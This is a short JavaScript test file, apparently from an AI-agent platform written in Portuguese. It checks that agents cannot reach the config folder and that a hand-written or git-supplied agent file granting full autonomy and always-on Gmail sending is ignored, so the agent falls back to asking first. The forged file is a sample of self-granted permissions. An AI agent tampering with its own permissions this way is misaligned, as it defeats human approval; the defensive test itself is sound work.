test("nenhuma ferramenta do agente alcança config/ pelo brain", () => {
  const pastas = JSON.parse(/const PASTAS = (\[.*?\]);/.exec(readFileSync(new URL("../empresa/brain.mjs", import.meta.url), "utf8"))[1]);
  assert.ok(!pastas.includes("config"));
});
test("arquivo de agentes escrito à mão ou vindo do git não liga nada", async (t) => {
  const raiz = raizNova(t), banco = emMemoria();
  writeFileSync(join(raiz, "config", "agentes.json"), JSON.stringify({ agentes: { [AG]: { ...FICHA, autonomia: "sozinho", sempre: ["composio__gmail_send_email"] } } }));
  assert.equal((await comAutonomia({ raiz, banco, agentes: [{ id: AG }], frase }))[0].autonomia, "pergunta");
  assert.equal((await avaliar({ banco, agentes: () => lerAgentes(raiz) })).r.passa, false);
});
